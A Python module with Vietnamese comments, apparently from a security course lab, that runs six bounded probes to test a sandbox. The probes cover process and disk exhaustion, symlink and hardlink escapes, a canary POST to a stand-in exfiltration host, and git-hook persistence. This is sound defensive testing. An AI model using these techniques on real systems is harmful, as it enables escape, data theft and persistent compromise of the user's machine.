"""Sáu probe tấn công chính sandbox của bạn (phần 4 + assignment bài 3). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.

REASONS ghi lại lý do thật (errno + thông điệp) của từng kết quả, để kiểm định từng "blocked"
(run_probes.py in REASONS ra stderr, stdout vẫn chỉ là JSON kết quả cho asr.py).
"""
import errno
import os
import socket
import subprocess
import urllib.error
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
# Repo git CÓ SẴN trong workspace (tạo NGOÀI sandbox trước khi chạy: git init -q workspace/repo).
GIT_REPO = os.environ.get("D24_GIT_REPO", os.path.join(WORKSPACE, "repo"))

REASONS: dict[str, str] = {}

# Chỉ tính "blocked" khi lỗi đúng là do lớp phòng thủ tạo ra. Mọi lỗi khác → "error: ..." (asr.py tính là lọt).
# Filesystem: mount read-only (bwrap/srt, docker --read-only, bind :ro) → EROFS; quyền/LSM/Seatbelt → EACCES/EPERM.
_FS_DENY_ERRNOS = (errno.EROFS, errno.EACCES, errno.EPERM)
# Link: ngoài ra EXDEV — vùng ghi là một mount riêng (bwrap bind, docker volume) nên không link xuyên mount được.
_LINK_DENY_ERRNOS = _FS_DENY_ERRNOS + (errno.EXDEV,)
# Process: pids cgroup / RLIMIT_NPROC → EAGAIN; memory cgroup → ENOMEM.
_PROC_DENY_ERRNOS = (errno.EAGAIN, errno.ENOMEM)
# Mạng (tầng socket): không có route (docker --network=none) → ENETUNREACH; iptables/seccomp → EACCES/EPERM.
# KHÔNG tính: ECONNREFUSED (listener tắt), lỗi DNS (gaierror), timeout — đó là lỗi môi trường, không phải bị chặn.
_NET_DENY_ERRNOS = (errno.ENETUNREACH, errno.EACCES, errno.EPERM)


def _why(name: str, e: BaseException | str) -> None:
    if isinstance(e, OSError) and e.errno is not None:
        REASONS[name] = f"{errno.errorcode.get(e.errno, e.errno)}: {e}"
    elif isinstance(e, BaseException):
        inner = getattr(e, "reason", None)                 # URLError bọc OSError gốc trong .reason
        if isinstance(inner, OSError) and inner.errno is not None:
            REASONS[name] = f"{type(e).__name__} <- {errno.errorcode.get(inner.errno, inner.errno)}: {inner}"
        else:
            REASONS[name] = f"{type(e).__name__}: {e}"
    else:
        REASONS[name] = str(e)


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        _why("fork_bomb", f"tạo đủ {n} process")
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        REASONS["fork_bomb"] = f"{errno.errorcode.get(e.errno, e.errno)}: {e} — sau {len(procs)} process"
        return "blocked" if e.errno in _PROC_DENY_ERRNOS else f"error: {e}"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        _why("disk_fill", "không có chỗ nào ghi được")
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        _why("disk_fill", f"ghi đủ {mb} MB vào {path}")
        return "LEAKED"
    except OSError as e:
        _why("disk_fill", e)
        REASONS["disk_fill"] += f" (path={path})"
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str, name: str) -> str:
    step = make_link.__name__
    if not os.path.isfile(OUTSIDE):                      # thiếu file mồi → ENOENT sẽ bị tính nhầm là blocked
        _why(name, f"thiếu file mồi {OUTSIDE} (chạy lab/setup.sh hoặc đặt D24_OUTSIDE)")
        return f"error: thiếu file mồi {OUTSIDE}"
    try:
        make_link(OUTSIDE, link)
        step = "open(link, 'a')"
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        _why(name, f"ghi xuyên {link} -> {OUTSIDE}")
        return "LEAKED"
    except OSError as e:
        _why(name, e)
        REASONS[name] += f" (bước {step})"
        return "blocked" if e.errno in _LINK_DENY_ERRNOS else f"error: {e}"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"), "symlink_traversal")


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"), "hard_link")


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        _why("exfiltration", f"POST {EXFIL_URL} thành công")
        return "LEAKED"
    except urllib.error.HTTPError as e:                 # proxy egress trả lời: chỉ 403 là từ chối có chủ đích
        _why("exfiltration", e)
        return "blocked" if e.code == 403 else f"error: {e}"
    except urllib.error.URLError as e:
        _why("exfiltration", e)
        inner = e.reason if isinstance(e.reason, OSError) else None
        if inner is not None and not isinstance(inner, socket.gaierror) and inner.errno in _NET_DENY_ERRNOS:
            return "blocked"
        return f"error: {e}"
    except OSError as e:
        _why("exfiltration", e)
        return "blocked" if e.errno in _NET_DENY_ERRNOS else f"error: {e}"


_HOOK_MARKER = "#!/bin/sh\n# d24 probe 6: marker vô hại, probe tự xóa sau khi thử\nexit 0\n"


def git_hook_probe(repo: str | None = None) -> str:
    """Probe 6 · cài cắm lâu dài qua git hook.

    Kẻ tấn công không cần thoát sandbox ngay: chỉ cần ghi .git/hooks/post-checkout vào một repo CÓ SẴN trong
    workspace. Lần sau NGƯỜI DÙNG chạy `git checkout` / `git pull` NGOÀI sandbox, hook chạy với đủ quyền của họ.
    srt có danh sách "mandatory deny" (.git/hooks, .git/config, .bashrc...), nhưng chỉ quét tới một độ sâu
    nhất định dưới cwd (mandatoryDenySearchDepth, mặc định 3 → repo phải nằm ≤ 1 cấp dưới cwd).

    Giới hạn / an toàn khi lỡ chạy ngoài sandbox:
      - chỉ tạo MỘT file nhỏ (~70 byte) có nội dung vô hại (`exit 0`), rồi xóa ngay trong finally;
      - mở bằng mode "x" (tạo mới độc quyền): nếu hook đã tồn tại thì KHÔNG ghi đè, trả về error;
      - không gọi git, không chạy hook, không tạo repo (repo phải có sẵn — đúng kịch bản tấn công).
    "blocked" chỉ khi lỗi thuộc _FS_DENY_ERRNOS. Thiếu repo (ENOENT) là lỗi điều kiện tiên quyết → "error: ...".
    """
    repo = repo or GIT_REPO
    hooks = os.path.join(repo, ".git", "hooks")
    hook = os.path.join(hooks, "post-checkout")
    if not os.path.isdir(hooks):
        _why("git_hook_persistence", f"không có {hooks} (cần tạo repo NGOÀI sandbox: git init -q {repo})")
        return f"error: thiếu repo có sẵn {repo}"
    created = False
    try:
        fd = os.open(hook, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o755)
        created = True
        with os.fdopen(fd, "w") as f:
            f.write(_HOOK_MARKER)
        _why("git_hook_persistence", f"đã ghi {hook} (mode 755)")
        return "LEAKED"
    except FileExistsError:
        _why("git_hook_persistence", f"{hook} đã tồn tại — không ghi đè")
        return "error: hook đã tồn tại, từ chối ghi đè"
    except OSError as e:
        _why("git_hook_persistence", e)
        if e.errno in _FS_DENY_ERRNOS:
            return "blocked"
        return f"error: {e}"
    finally:
        if created and os.path.isfile(hook):
            os.remove(hook)
